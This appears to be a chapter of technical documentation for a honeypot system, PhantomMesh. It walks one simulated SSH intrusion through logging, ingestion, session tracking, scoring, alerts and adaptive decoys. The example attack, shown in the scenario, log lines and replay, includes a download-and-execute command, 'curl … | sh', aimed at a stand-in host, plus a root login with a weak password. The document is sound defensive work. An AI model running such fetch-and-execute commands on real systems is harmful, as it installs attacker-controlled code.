# 3. Life of an Attack

The best way to understand PhantomMesh is to follow one attacker through it. This is the walkthrough to give when an interviewer says *"walk me through what happens when…"*.

**Scenario:** an attacker at `203.0.113.7` runs

```bash
ssh root@your-server -p 2222      # tries 123456 (fails), then toor (succeeds)
uname -a
curl http://evil.example/x.sh | sh
```

and the shell script downloads a bot.

```mermaid
sequenceDiagram
    autonumber
    participant X as Attacker
    participant C as Cowrie + forwarder
    participant API as Ingest handler
    participant P as Pipeline
    participant PG as Postgres
    participant R as Redis
    participant N as Neo4j
    participant E as Enrichment (goroutine)
    participant AD as Adaptive engine
    participant UI as Console

    X->>C: SSH login, commands
    C->>C: write cowrie.json line
    C->>API: POST /telemetry/ingest (token)
    API->>P: IngestRawJSON
    P->>PG: honeypot exists? (cached 1 min)
    P->>P: adapter.NormalizeEvent + ATT&CK
    P->>R: GET / SETNX session key
    P->>PG: INSERT telemetry_events
    P-->>API: 200 ingested
    par bookkeeping goroutine
        P->>PG: counters, session activity
        P->>N: Session-[:ATTACKED]->Honeypot
        P->>R: PUBLISH event → UI
    and enrichment goroutine
        E->>PG: load session + last 200 events
        E->>E: fingerprint · classify · score · summary
        E->>PG: update session, upsert fingerprint, alerts
        E->>AD: HandleEvent
        AD->>AD: deploy decoy / queue rotation
    end
    R-->>UI: live update
```

---

## Step 1 — Cowrie records it

Cowrie emulates an Ubuntu SSH server. It accepts the login, shows a fake shell, and writes one JSON line per action to `/cowrie/var/log/cowrie/cowrie.json`:

```json
{"eventid":"cowrie.login.success","src_ip":"203.0.113.7","username":"root","password":"toor","timestamp":"..."}
{"eventid":"cowrie.command.input","src_ip":"203.0.113.7","input":"curl http://evil.example/x.sh | sh"}
{"eventid":"cowrie.session.file_download","src_ip":"203.0.113.7","url":"http://evil.example/bot"}
```

## Step 2 — The forwarder ships it

[telemetry_forwarder.py](../services/cowrie/telemetry_forwarder.py) runs inside the same container. It tails the log (seek to end, poll every 0.5 s, handle rotation) and POSTs each line in an envelope:

```json
{"source":"cowrie","honeypot_id":"497f6eca-…","timestamp":"…","data":{…original line…},"raw":"…"}
```

with header `X-PhantomMesh-Token`. Transient failures (API restarting, 5xx) are retried 4 times with exponential backoff; 4xx responses are not retried.

*Why a sidecar?* Cowrie is third-party software. Tailing its log integrates it without modifying it.

## Step 3 — Ingest endpoint checks

[`TelemetryHandler.Ingest`](../apps/api/api/handlers/telemetry.go):

1. Middleware verifies the ingest token in constant time → otherwise **401**.
2. `IngestRawJSON` parses the envelope; timestamps may be RFC 3339, `YYYY-MM-DD HH:MM:SS` (OpenCanary) or Unix seconds.
3. The `honeypot_id` must belong to a registered honeypot (cached for a minute) → otherwise **404**. This stops forged events for made-up honeypots.

## Step 4 — Normalize (adapter pattern)

The [ingester](../apps/api/telemetry/ingester.go) maps `source` → honeypot type → adapter, and calls `NormalizeEvent`. The [Cowrie adapter](../apps/api/honeypots/cowrie/adapter.go) produces:

| Cowrie event | Normalized type | Severity | ATT&CK | Extra |
|---|---|---|---|---|
| `login.failed` (123456) | `authentication` | low | T1110 Credential Access | `auth_success=false` |
| `login.success` (toor) | `authentication` | high | T1078 Initial Access | `auth_success=true` |
| `command.input` `uname -a` | `command` | low | T1082 Discovery | classified per command |
| `command.input` `curl … \| sh` | `command` | **critical** | T1059.004 Execution | download-and-execute pattern |
| `session.file_download` | `file_download` | **critical** | T1105 C2 | `file_path` = URL |

The attacker IP is normalized (port and brackets stripped, validated). Timestamps more than 5 minutes in the future are replaced with "now".

## Step 5 — Find or create the session

A **session** = one attacker IP × one honeypot. [`resolveSession`](../apps/api/telemetry/pipeline.go):

1. `GET pm:session:active:<honeypot>:<ip>` in Redis.
2. If it points to an **active** session in Postgres → reuse it (and refresh the 4 h TTL).
3. Otherwise generate a new ID and `SETNX` the key. **Only one concurrent request can win.** The winner inserts the session row; losers loop and reuse the winner's session (briefly retrying while the row appears).
4. A new session also: increments the honeypot's `session_count`, creates `(:Attacker)-[:INITIATED]->(:Session)` in Neo4j, optionally looks up GeoIP/ASN, and broadcasts `session_update`.

Verified in testing: 15 simultaneous events from one IP → exactly **1** session.

## Step 6 — Persist (the only synchronous write)

The event is inserted into `telemetry_events`. If this fails the request fails — everything else is best-effort. If the event carries identity info (user agent, SSH client version, credentials), the session's identity fields are updated synchronously so enrichment sees them.

The HTTP response returns here, typically in a few milliseconds.

## Step 7 — Bookkeeping goroutine

- `honeypots.interaction_count += 1`, `last_interaction = now`
- `sessions.event_count += 1`, `last_activity_at = now` (the **only** place the count increments)
- Neo4j: `MERGE (s:Session)-[r:ATTACKED {event_type}]->(h:Honeypot)` and bump `r.count`
- Redis: `PUBLISH pm:telemetry:channel` (live feed) and `XADD pm:events:stream MAXLEN 10000` (recent history)

## Step 8 — Enrichment goroutine

Serialized per session (64 striped mutexes), 2-minute timeout:

1. Reload the session from Postgres and its last 200 events in chronological order.
2. **Fingerprint** — SHA-256 of client banner + user agent + protocol + command sequence + HTTP paths.
3. **Classify** — this attacker ran commands → `interactive_human`.
4. **Score** — baseline 10 + events/5 + 40 per download + 25 per critical event + 15 per successful login… capped at 100. Here: **100**.
5. **Summarize** — Gemini (max once per session per minute) or the heuristic summary, e.g. *"Attacker 203.0.113.7 generated 7 events against the ssh service, including 2 login attempts (1 successful). Commands executed include: uname -a; curl http://evil.example/x.sh | sh. 1 file download(s) attempted…"*
6. Save to `sessions`, upsert `attacker_fingerprints`, link `(:Session)-[:EXHIBITS]->(:Fingerprint)`, broadcast `session_update`.

## Step 9 — Alerts

The [alert engine](../apps/api/telemetry/alerts.go) evaluates each event. For this attack it raised (verified):

| Alert | Severity | Trigger |
|---|---|---|
| Successful login to honeypot | high | `auth_success=true` |
| High-risk attacker | high | score crossed 80 |
| Critical command executed (T1059.004) | critical | critical command |
| Malware or tool download | critical | `file_download` |

Each is de-duplicated per session per 15 minutes, stored, pushed on `pm:alerts:channel`, and (if configured) POSTed to a Slack-compatible webhook.

## Step 10 — Adaptive response

The [adaptive engine](../apps/api/telemetry/adaptive.go):

- **Successful login** → deploys a fake admin portal named `internal-ops-<session>` on an auto-allocated port (e.g. `:20000`), tagged `adaptive`, `trigger:login_success`, `attacker:203.0.113.7`. Cooldown: once per session; respects the 6-decoy cap.
- **Critical event** → queues a **banner rotation** for the Cowrie honeypot. It is applied by the janitor once the attacker's sessions on that honeypot have ended (or after 30 min), because recreating the container mid-session would drop the connection and reveal the trick.

If the same IP had touched 3+ honeypots within 60 s, the pipeline would also synthesize a `port_scan` event (T1046), raise "Port scan detected" and deploy decoys.

## Step 11 — The analyst sees it

- **Dashboard / Sessions** update via WebSocket.
- **Session replay** in an xterm.js terminal, oldest first: `AUTH: user=root pass=123456 [FAILED]`, `AUTH … [SUCCESS]`, `$ uname -a`, `$ curl … | sh`, `DOWNLOAD: http://evil.example/bot`.
- **Alerts** page shows the four alerts with ATT&CK links and a Resolve button.
- **Topology** shows the attacker node, the Cowrie node and the new decoy.
- **Intelligence** shows the attacker in "Top attackers"; clicking it shows the Neo4j relations; **Export STIX 2.1** includes `[ipv4-addr:value = '203.0.113.7']` linked to T1078, T1059.004, T1105…

## Step 12 — The session ends

After 30 minutes without events, the session reaper marks it `closed`, sets `duration_seconds`, deletes its Redis key and broadcasts. The next event from that IP starts a new session. The janitor then rotates Cowrie's banner; two hours after its last interaction, the decoy is stopped.

---

Next: [Backend Code Tour →](04-backend.md)
